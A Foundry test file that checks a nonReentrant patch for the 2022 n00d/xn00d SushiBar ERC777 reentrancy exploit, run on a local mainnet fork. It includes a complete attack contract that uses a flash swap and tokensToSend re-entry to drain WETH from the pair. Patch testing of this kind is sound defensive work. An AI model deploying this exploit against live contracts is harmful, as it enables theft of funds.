// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";

// Patch verification for the n00d / xn00d SushiBar (Oct 2022) ERC777 reentrancy.
//
// The fix (patch/fix.diff): SushiBar gets a `nonReentrant` lock on enter() and leave().
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/SushiBar.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-10-N00d_exp --match-path test/N00d_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ISushiBar {
    function enter(uint256) external;
    function leave(uint256) external;
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IERC1820 {
    function setInterfaceImplementer(address account, bytes32 interfaceHash, address implementer) external;
}

IERC20Like constant N00D = IERC20Like(0x2321537fd8EF4644BacDCEec54E5F35bf44311fA);
IERC20Like constant WETH = IERC20Like(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20Like constant XN00D = IERC20Like(0x3561081260186E69369E6C32F280836554292E08);
ISushiBar constant BAR = ISushiBar(0x3561081260186E69369E6C32F280836554292E08);
IPair constant PAIR = IPair(0x5476DB8B72337d44A6724277083b1a927c82a389);
IERC1820 constant REGISTRY = IERC1820(0x1820a4B7618BdE71Dce8cdc73aAB6C95905faD24);

/// The DeFiHackLabs attack from test/N00d_exp.sol, moved into its own contract so it can
/// run against both versions (same calls, same order, same amounts).
contract N00dAttacker {
    uint256 internal i;
    uint256 internal enterAmount;
    uint256 internal n00dReserve;

    function run() external {
        REGISTRY.setInterfaceImplementer(
            address(this), 0x29ddb589b1fb5fc7cf394961c1adf5f8c6454761adf795e67fe149f658abe895, address(this)
        );
        N00D.approve(address(BAR), type(uint256).max);
        for (int256 j = 1; j < 5; j++) {
            (n00dReserve,,) = PAIR.getReserves();
            PAIR.swap(n00dReserve - 1e18, 0, address(this), new bytes(1));
        }
        (n00dReserve,,) = PAIR.getReserves();
        PAIR.swap(n00dReserve - 1e18, 0, address(this), new bytes(1));
        uint256 amountIn = N00D.balanceOf(address(this));
        (uint256 n00dR, uint256 wethR,) = PAIR.getReserves();
        uint256 amountOut = amountIn * 997 * wethR / (amountIn * 997 + n00dR * 1000);
        N00D.transfer(address(PAIR), amountIn);
        PAIR.swap(0, amountOut, address(this), "");
        WETH.transfer(msg.sender, WETH.balanceOf(address(this)));
    }

    function uniswapV2Call(address, uint256, uint256, bytes calldata) external {
        i = 0;
        enterAmount = N00D.balanceOf(address(this)) / 5;
        BAR.enter(enterAmount);
        BAR.leave(XN00D.balanceOf(address(this)));
        N00D.transfer(address(PAIR), n00dReserve * 1000 / 997 + 1000);
    }

    function tokensToSend(address, address, address to, uint256, bytes calldata, bytes calldata) external {
        if (to == address(BAR) && i < 2) {
            i++;
            BAR.enter(enterAmount);
        }
    }

    function tokensReceived(address, address, address, uint256, bytes calldata, bytes calldata) external {}
}

contract N00dPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x3561081260186e69369e6c32f280836554292e08.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_826_379);
        vm.label(address(BAR), "SushiBar (xn00d)");
        vm.label(address(N00D), "n00d (ERC777)");
        vm.label(address(PAIR), "n00d/WETH pair");
    }

    function _applyPatch() internal {
        vm.etch(address(BAR), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched SushiBar lets the attack drain WETH from the pair.
    function test_vulnerable_exploitDrainsPairWeth() public {
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        N00dAttacker attacker = new N00dAttacker();
        attacker.run();
        uint256 profit = WETH.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WETH lost", pairWethBefore - WETH.balanceOf(address(PAIR)), 18);
        assertGt(profit, 20 ether, "vulnerable SushiBar should be exploitable");
    }

    /// The patched SushiBar: the same attack reverts at the nested enter(), nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = WETH.balanceOf(address(PAIR));
        uint256 pairN00dBefore = N00D.balanceOf(address(PAIR));
        uint256 barN00dBefore = N00D.balanceOf(address(BAR));
        uint256 sharesBefore = XN00D.totalSupply();

        N00dAttacker attacker = new N00dAttacker();
        vm.expectRevert(bytes("SushiBar: reentrant call"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH profit", WETH.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: pair WETH after", WETH.balanceOf(address(PAIR)), 18);
        assertEq(WETH.balanceOf(address(this)), 0, "no WETH profit");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker holds no WETH");
        assertEq(WETH.balanceOf(address(PAIR)), pairWethBefore, "pair keeps its WETH");
        assertEq(N00D.balanceOf(address(PAIR)), pairN00dBefore, "pair keeps its n00d");
        assertEq(N00D.balanceOf(address(BAR)), barN00dBefore, "SushiBar keeps its n00d");
        assertEq(XN00D.totalSupply(), sharesBefore, "no xn00d minted");
    }

    /// The patch keeps the bar working: an honest user enters twice and leaves at the fair price.
    function test_patched_enterAndLeaveAtFairPrice() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 1_000 ether;
        deal(address(N00D), alice, 2 * amount);

        vm.startPrank(alice);
        N00D.approve(address(BAR), type(uint256).max);

        uint256 expectedShares = amount * XN00D.totalSupply() / N00D.balanceOf(address(BAR));
        BAR.enter(amount);
        assertEq(XN00D.balanceOf(alice), expectedShares, "shares at the pre-deposit price");
        assertEq(N00D.balanceOf(alice), amount, "deposit pulled");

        // The lock was released: a second enter in a later call works.
        uint256 expectedShares2 = amount * XN00D.totalSupply() / N00D.balanceOf(address(BAR));
        BAR.enter(amount);
        assertEq(XN00D.balanceOf(alice), expectedShares + expectedShares2, "second enter minted");

        BAR.leave(XN00D.balanceOf(alice));
        vm.stopPrank();

        emit log_named_decimal_uint("patched: alice n00d after enter x2 + leave", N00D.balanceOf(alice), 18);
        assertEq(XN00D.balanceOf(alice), 0, "all shares burned");
        assertApproxEqAbs(N00D.balanceOf(alice), 2 * amount, 2, "alice gets her deposit back (rounding only)");
        assertLe(N00D.balanceOf(alice), 2 * amount, "never more than deposited");
    }
}
